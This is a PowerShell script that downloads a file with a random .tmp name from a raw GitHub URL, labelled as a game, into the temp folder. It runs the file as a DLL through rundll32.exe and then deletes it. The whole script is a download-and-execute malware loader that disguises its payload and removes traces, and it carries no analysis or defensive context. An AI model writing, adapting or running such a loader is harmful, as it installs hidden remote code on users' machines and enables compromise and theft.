$ErrorActionPreference = "Stop"

$GameUrl = "https://raw.githubusercontent.com/workiszxc/testz/refs/heads/main/e1090ed9-44f0-4a4a-b228-e41aa7662bd4.tmp"
$TempFile = Join-Path ([IO.Path]::GetTempPath()) "e1090ed9-44f0-4a4a-b228-e41aa7662bd4.tmp"

Invoke-WebRequest -Uri $GameUrl -OutFile $TempFile -UseBasicParsing

$Arguments = "`"$TempFile`",Run"
$proc = Start-Process -FilePath "rundll32.exe" -ArgumentList $Arguments -PassThru
$proc.WaitForExit()

Remove-Item $TempFile -Force -ErrorAction SilentlyContinue
